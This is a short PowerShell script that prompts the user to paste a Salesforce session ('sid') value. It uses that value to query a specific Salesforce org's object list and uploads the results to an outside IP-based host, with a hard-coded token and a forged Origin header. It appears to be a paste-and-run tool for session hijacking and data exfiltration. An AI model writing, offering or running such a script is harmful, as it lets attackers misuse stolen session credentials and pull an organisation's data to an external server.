& {
  $ErrorActionPreference = "Stop"
  $salesforceOrigin = "https://service360.my.salesforce.com"
  $uploadUrl = "https://185-93-223-82.sslip.io/send/sobjects?token=vOnYJUX5V0MjtpXmKoDRon-785QXT68-bo6gUv_qyNs"
  $sid = Read-Host "Paste the Salesforce sid value"
  if ([string]::IsNullOrWhiteSpace($sid)) {
    throw "No Salesforce sid value provided"
  }
  $sid = $sid.Trim()
  try {
    $metadata = Invoke-RestMethod -Uri ($salesforceOrigin + "/services/data/v63.0/sobjects") -Method Get -Headers @{
      Accept = "application/json"
      Authorization = "Bearer $sid"
    } -MaximumRedirection 0 -TimeoutSec 60
    $names = @(
      $metadata.sobjects |
        ForEach-Object { $_.name } |
        Where-Object { $_ -is [string] -and $_.Length -gt 0 } |
        Sort-Object -Unique
    )
    if ($names.Count -eq 0) {
      throw "Salesforce returned no sObject names"
    }
    Write-Host ("[sobjects] " + $names.Count + " names received; uploading names only")
    $body = [System.Text.Encoding]::UTF8.GetBytes(($names -join "`n") + "`n")
    $result = Invoke-RestMethod -Uri $uploadUrl -Method Post -Headers @{
      Origin = $salesforceOrigin
    } -ContentType "text/plain; charset=utf-8" -Body $body -MaximumRedirection 0 -TimeoutSec 60
    if (-not $result.ok) {
      throw "Upload was not accepted"
    }
    Write-Host ("[sobjects] Uploaded " + $result.count + " sObject names")
  }
  catch {
    Write-Error ("[sobjects] Failed: " + $_.Exception.Message)
  }
  finally {
    Remove-Variable sid -ErrorAction SilentlyContinue
  }
}
